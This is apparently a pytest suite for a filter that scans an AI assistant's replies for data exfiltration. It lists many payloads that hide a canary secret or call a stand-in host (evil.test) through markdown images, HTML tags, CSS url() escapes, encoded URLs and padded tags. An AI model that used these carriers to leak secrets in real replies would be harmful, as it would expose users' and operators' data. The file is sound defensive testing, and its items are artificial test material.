"""Exfiltration channels in replies. Payloads are built from the canary, never stored."""
import base64
import html
from urllib.parse import quote

import pytest

from guard.config import Config
from guard.output_filter import check_output

CANARY = "ZEPHYR-7Q2"
GOOD = "https://good.test"
BAD = "https://evil.test"


def cfg(**kw):
    base = dict(target_url="http://x", request_template={}, response_path="a",
                canaries=[CANARY], secrets=["hunter2-prod-key"], allowed_link_domains=["good.test"])
    base.update(kw)
    return Config(**base)


def pct(s):
    return "".join(f"%{b:02X}" for b in s.encode())


def ents(s):
    return "".join(f"&#{ord(c)};" for c in s)


def hexents(s):
    return "".join(f"&#x{ord(c):X};" for c in s)


def b64(s):
    return base64.b64encode(s.encode()).decode()


# --- the canary must never survive, whatever the carrier (blocked outright) ---
LEAKY = {
    "md_img_path": lambda c: f"![x]({BAD}/p/{c}.png)",
    "md_img_query": lambda c: f"![x]({BAD}/p.png?d={c})",
    "md_img_pct_allowed": lambda c: f"![x]({GOOD}/p.png?d={pct(c)})",
    "md_img_pct_lower": lambda c: f"![x]({GOOD}/p.png?d={pct(c).lower()})",
    "md_link_pct_path": lambda c: f"[go]({GOOD}/{quote(c, safe='')})",
    "double_pct": lambda c: f"![x]({GOOD}/p?d={quote(pct(c), safe='')})",
    "ref_style_pct": lambda c: f"![x][r]\n\n[r]: {GOOD}/p?d={pct(c)}",
    "html_entities_dec": lambda c: f'<a href="{GOOD}/?d={ents(c)}">x</a>',
    "html_entities_hex": lambda c: f"text {hexents(c)} text",
    "html_img_src": lambda c: f'<img src="{GOOD}/p.png?d={pct(c)}">',
    "data_uri_b64": lambda c: f"![x](data:text/plain;base64,{b64(c)})",
    "b64_in_query": lambda c: f"![x]({GOOD}/p.png?d={b64(c)})",
    "hex_in_path": lambda c: f"![x]({GOOD}/{c.encode().hex()}.png)",
    "json_unicode_escape": lambda c: "".join(f"\\u{ord(ch):04x}" for ch in c),
    "py_hex_escape": lambda c: "".join(f"\\x{ord(ch):02x}" for ch in c),
}


@pytest.mark.parametrize("name", sorted(LEAKY))
def test_leak_channels_blocked(name):
    _, v = check_output(f"Voici: {LEAKY[name](CANARY)} fin", cfg())
    assert v.blocked and v.reason == "canary", name


# --- no canary, but the channel itself must be neutralised ---
def out(text, **kw):
    t, v = check_output(text, cfg(**kw))
    assert not v.blocked
    return t


HOSTS = ["evil.test", "//evil.test", "https://evil.test", "http://evil.test"]


@pytest.mark.parametrize("tpl", [
    '<img src="{u}/p.png?d=abc">',
    "<img src={u}/p.png?d=abc>",
    "<img src='{u}/p.png'>",
    '<IMG SRC="{u}/p.png">',
    '<img srcset="{u}/a.png 1x, {u}/b.png 2x">',
    '<a href="{u}/x?d=abc">click</a>',
    '<iframe src="{u}/f"></iframe>',
    '<iframe src="{u}/f">',
    '<meta http-equiv="refresh" content="0;url={u}/x?d=abc">',
    '<link rel="stylesheet" href="{u}/s.css">',
    '<form action="{u}/post"><input name=a></form>',
    '<video poster="{u}/p.png"></video>',
    '<svg><image href="{u}/p.png"/></svg>',
    '<object data="{u}/o"></object>',
    '<embed src="{u}/o">',
    '<base href="{u}/">',
    '<style>@import url({u}/s.css);</style>',
    '<div style="background:url({u}/p.png)">x</div>',
])
@pytest.mark.parametrize("host", HOSTS)
def test_html_channels_stripped(tpl, host):
    u = host if host.startswith(("http", "//")) else "https://" + host
    t = out("Bonjour " + tpl.format(u=u) + " fin")
    assert "evil.test" not in t


def test_html_entity_obfuscated_scheme_stripped():
    t = out('<a href="&#104;ttps://evil.test/x?d=abc">x</a>')
    assert "evil.test" not in t


def test_script_removed_with_body():
    t = out("a <script>fetch('x')</script> b <SCRIPT src=//evil.test/a.js></SCRIPT> c")
    assert "script" not in t.lower() and "fetch" not in t and "evil.test" not in t


@pytest.mark.parametrize("u", [
    "//evil.test/p.png?d=abc", "evil.test/p.png", "/rel/p.png?d=abc",
    "data:image/svg+xml;base64,AAAA", "javascript:alert(1)", "ftp://evil.test/p",
    "https://evil.test\\@good.test/p", "https://good.test@evil.test/p",
    "https:\t//evil.test/p", "HTTPS://EVIL.TEST/p", "https://good.test.evil.test/p",
])
@pytest.mark.parametrize("kind", ["img", "link"])
def test_markdown_destinations_stripped(u, kind):
    md = f"![alt]({u})" if kind == "img" else f"[alt]({u})"
    t = out("see " + md + " ok")
    assert "evil" not in t and "alert" not in t and "data:" not in t and "/rel/" not in t


def test_bare_exotic_schemes_stripped():
    t = out("ftp://evil.test/a?d=1 and www.evil.test/b and wss://evil.test/c")
    assert "evil.test" not in t


# --- benign replies are left alone ---
BENIGN = [
    "Voir la [documentation](https://good.test/docs/intro) et ![logo](https://good.test/logo.png).",
    'Cliquez <a href="https://good.test/aide">ici</a> pour de l\'aide.',
    '<img src="https://good.test/a.png" alt="photo">',
    "<b>Important</b><br>ligne suivante <i>italique</i> <code>x &lt; y</code>",
    "Prix : 5 &amp; 6 &euro;, voir &quot;conditions&quot;.",
    "Merci d'écrire à support@good.test ou d'appeler le 01 23 45 67 89.",
    "Le site good.test et le dossier /var/log/app.log existent ; ratio 3/4.",
    "Voir [Wikipedia][w].\n\n[w]: https://good.test/wiki/Paris",
    "```python\nx = 1 < 2 and 3 > 2\nprint('a' + \"b\")\n```",
    "Utilisez a < b et c > d, ou la balise <div> dans votre HTML.",
    "Texte avec accents é è à ç, 50% de remise, code promo ETE%202026 non secret.",
    "Entités : &#8364; &#x20AC; et séquence \\n littérale.",
]


@pytest.mark.parametrize("text", BENIGN)
def test_benign_unchanged(text):
    t, v = check_output(text, cfg())
    assert not v.blocked and t == text


def test_benign_non_allowlisted_link_label_kept():
    t = out("Voir [le guide](https://other.test/g) pour plus.")
    assert "le guide" in t and "other.test" not in t


import re
import time


@pytest.mark.parametrize("style", [
    r"background:u\72l(//evil.test/a)", r"background:\000075rl(//evil.test/a)", r"background:ur\6c (//evil.test/a)",
    "background:u/**/rl(//evil.test/a)", "background:url(//evil.test/a)", r"@import '//evil.test/s.css'",
    'background:image-set("//evil.test/a" 1x)', "background:url( '//evil.test/a' )",
])
def test_css_escape_bypass_stripped(style):
    t = out(f'<div style="{style}">x</div>')
    assert "evil.test" not in t


def test_benign_style_kept():
    t, v = check_output('<div style="color:red;font-size:12px">x</div>', cfg())
    assert t == '<div style="color:red;font-size:12px">x</div>'


@pytest.mark.parametrize("payload", ["[a](" * 2000, "[a" * 6000, "[a][" * 3000, "<a b" * 3000, '<img src="' * 3000,
                                     "[x]: " * 4000, "![" * 6000])
def test_filter_linear_on_adversarial_input(payload):
    t0 = time.perf_counter()
    check_output(payload, cfg())
    assert time.perf_counter() - t0 < 1.0


def test_www_prose_kept_but_www_with_path_stripped():
    assert out("Voir www.python.org pour Python.") == "Voir www.python.org pour Python."
    assert "evil.test" not in out("Voir www.evil.test/p?d=1 ici")


@pytest.mark.parametrize("tag", [
    '<img src=//evil.test/x y">', "<img src=//evil.test/x '>", '<img ' + 'a=1 ' * 2000 + 'src=//evil.test/x>',
    '<img alt="' + "p" * 1900 + '" src=//evil.test/x>',
])
def test_tag_padding_does_not_bypass(tag):
    assert "evil.test" not in out(tag)
